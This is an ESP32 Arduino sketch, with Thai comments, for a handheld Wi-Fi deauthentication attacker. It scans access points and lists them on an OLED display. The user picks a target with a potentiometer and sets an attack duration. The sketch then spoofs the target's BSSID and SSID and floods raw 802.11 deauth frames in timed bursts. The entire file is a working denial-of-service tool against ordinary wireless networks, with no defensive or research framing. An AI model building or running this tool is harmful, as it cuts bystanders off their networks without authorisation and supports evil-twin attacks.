#include <WiFi.h>
#include <Wire.h>
#include <Adafruit_GFX.h>
#include <Adafruit_SSD1306.h>
#include "esp_wifi.h"

#define SCREEN_WIDTH 128
#define SCREEN_HEIGHT 64
#define OLED_RESET -1
#define I2C_SDA 21
#define I2C_SCL 22

#define POT_PIN 36
#define BTN_A 0
#define BTN_B 4

#define MAX_APS 20
#define MAX_DISPLAY 4

Adafruit_SSD1306 display(SCREEN_WIDTH, SCREEN_HEIGHT, &Wire, OLED_RESET);

String shortenSSID(const String &ssid, int maxLen) {
  if ((int)ssid.length() <= maxLen) return ssid;
  if (maxLen <= 3) return ssid.substring(0, maxLen);
  return ssid.substring(0, maxLen - 3) + "...";
}

struct APInfo {
  String ssid;
  uint8_t bssid[6];
  int channel;
  int rssi;
} apList[MAX_APS];

int apCount = 0;
int selectedIndex = 0;
int topDisplayIndex = 0;

bool isAttacking = false;

int animationFrame = 0;
unsigned long lastAnimTime = 0;

unsigned long attackStartTime = 0;
unsigned long attackDuration = 5000;
bool isCooldown = false;
bool settingMode = false;

uint8_t deauthPacket[26] = {
  0xC0, 0x00, 0x3A, 0x01,
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x07, 0x00
};

void scanWiFi() {
  apCount = WiFi.scanNetworks(false, true);
  if (apCount > MAX_APS) apCount = MAX_APS;

  for (int i = 0; i < apCount; ++i) {
    apList[i].ssid = WiFi.SSID(i);
    memcpy(apList[i].bssid, WiFi.BSSID(i), 6);
    apList[i].channel = WiFi.channel(i);
    apList[i].rssi = WiFi.RSSI(i);
  }
}

void showAPList() {
  display.clearDisplay();
  display.setTextSize(1);
  display.setTextColor(SSD1306_WHITE);
  display.setCursor(0, 0);
  display.println("No.                ");

  for (int i = 0; i < MAX_DISPLAY; ++i) {
    int idx = topDisplayIndex + i;
    if (idx >= apCount) break;

    display.setCursor(0, 10 + i * 12);
    if (idx == selectedIndex) display.print(">");
    else display.print(" ");

    String shortSSID = apList[idx].ssid;
    if (shortSSID.length() > 10) shortSSID = shortSSID.substring(0, 10);

    // ตรวจสอบว่าเป็น 2.4GHz หรือ 5GHz
    String band = (apList[idx].channel > 14) ? "5G" : "2G";

    display.printf("%-2d %-10s %s", idx + 1, shortSSID.c_str(), band.c_str());
  }

  display.display();
}

void showAttackingScreen() {
  display.clearDisplay();
  display.setTextSize(1);
  display.setTextColor(SSD1306_WHITE);

  // บรรทัด 1: SSID
  display.setCursor(0, 0);
  String ssidShort = shortenSSID(apList[selectedIndex].ssid, 21);
  display.println(ssidShort);

  // บรรทัด 2: BSSID
  display.setCursor(0, 12);
  for (int i = 0; i < 6; i++) {
    display.printf("%02X", apList[selectedIndex].bssid[i]);
    if (i < 5) display.print(":");
  }

  // บรรทัด 3: แสดงสถานะยิงหรือ cooldown พร้อมเวลานับถอยหลัง
  display.setCursor(0, 24);
  if (!isCooldown) {
    unsigned long elapsed = millis() - attackStartTime;
    float timeLeft = max(0.0, (attackDuration - elapsed) / 1000.0);
    display.printf("Time left: %.1fs", timeLeft);
  } else {
    unsigned long elapsed = millis() - attackStartTime;
    float cooldownLeft = max(0.0, (2000 - elapsed) / 1000.0);
    display.printf("Cooldown... %.1fs", cooldownLeft);
  }

  // บรรทัด 4: คำแนะนำกดปุ่ม B เพื่อหยุด
  display.setCursor(0, 44);
  display.print("Stop Push Button B");

  display.display();
}


void startAttack() {
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_MODE_APSTA);

  esp_wifi_set_mac(WIFI_IF_AP, apList[selectedIndex].bssid);
  esp_wifi_set_channel(apList[selectedIndex].channel, WIFI_SECOND_CHAN_NONE);
  WiFi.softAP(apList[selectedIndex].ssid.c_str(), nullptr, apList[selectedIndex].channel, 0, 4);

  memcpy(&deauthPacket[10], apList[selectedIndex].bssid, 6); // src
  memcpy(&deauthPacket[16], apList[selectedIndex].bssid, 6); // bssid
  isAttacking = true;
  animationFrame = 0;
  lastAnimTime = millis();
}

void stopAttack() {
  isAttacking = false;
  WiFi.softAPdisconnect(true);
  showAPList();
}

void sendDeauth() {
  esp_wifi_set_channel(apList[selectedIndex].channel, WIFI_SECOND_CHAN_NONE);
  for (int i = 0; i < 5; i++) {
    esp_wifi_80211_tx(WIFI_IF_STA, deauthPacket, sizeof(deauthPacket), false);
    delay(1);
  }
}

void setup() {
  pinMode(BTN_A, INPUT_PULLUP);
  pinMode(BTN_B, INPUT_PULLUP);

  Serial.begin(115200);
  Wire.begin(I2C_SDA, I2C_SCL);
  display.begin(SSD1306_SWITCHCAPVCC, 0x3C);
  display.clearDisplay();
  display.setTextColor(SSD1306_WHITE);
  display.setTextSize(1);
  display.setCursor(0, 0);
  display.println("Scanning...");
  display.display();

  WiFi.mode(WIFI_MODE_STA);
  scanWiFi();
  showAPList();
}

void loop() {
  if (apCount == 0) return;

  int potVal = analogRead(POT_PIN);
  int newIndex = map(potVal, 0, 4095, 0, apCount - 1);
  newIndex = constrain(newIndex, 0, apCount - 1);

  // โหมดเลือก AP ปกติ
  if (!isAttacking && !settingMode && newIndex != selectedIndex) {
    selectedIndex = newIndex;

    if (selectedIndex < topDisplayIndex) topDisplayIndex = selectedIndex;
    if (selectedIndex >= topDisplayIndex + MAX_DISPLAY)
      topDisplayIndex = selectedIndex - MAX_DISPLAY + 1;

    showAPList();
  }

  // กดปุ่ม A เพื่อเข้าสู่โหมดตั้งเวลา / หรือเริ่มยิง
  if (digitalRead(BTN_A) == LOW) {
    delay(200);
    if (!isAttacking && !settingMode) {
      settingMode = true;  // เข้าโหมดปรับเวลา
    } else if (settingMode) {
      settingMode = false;  // ออกจากโหมดปรับเวลาแล้วเริ่มยิง
      startAttack();
      attackStartTime = millis();
      isCooldown = false;
      showAttackingScreen();
    }
  }

  // กดปุ่ม B เพื่อหยุด
  if (digitalRead(BTN_B) == LOW) {
    delay(200);
    if (isAttacking || settingMode) {
      stopAttack();
      settingMode = false;
    }
  }

  // โหมดตั้งเวลา
  if (settingMode) {
    int potTime = analogRead(POT_PIN);
    int seconds = map(potTime, 0, 4095, 1, 30);  // 1–30 วินาที
    attackDuration = seconds * 1000;  

    display.clearDisplay();
    display.setTextSize(1);
    display.setCursor(0, 0);
    display.println("Set Attack Duration:");
    display.setTextSize(2);
    display.setCursor(10, 20);
    display.printf("%.1f sec", attackDuration / 1000.0);
    display.setTextSize(1);
    display.setCursor(0, 50);
    display.print("A=Start  B=Cancel");
    display.display();
    return;
  }

  // โหมดยิงจริง
  if (isAttacking) {
    unsigned long elapsed = millis() - attackStartTime;

    if (!isCooldown && elapsed < attackDuration) {
      sendDeauth();

      if (millis() - lastAnimTime > 200) {
        animationFrame++;
        lastAnimTime = millis();
        showAttackingScreen();
      }
    } else if (!isCooldown && elapsed >= attackDuration) {
      isCooldown = true;
      attackStartTime = millis();  // เริ่มนับเวลาพัก
      showAttackingScreen();
    } else if (isCooldown && elapsed >= 2000) {  // พัก 2 วิ
      isCooldown = false;
      attackStartTime = millis();  // กลับมายิงใหม่
      showAttackingScreen();
    }
  }
}
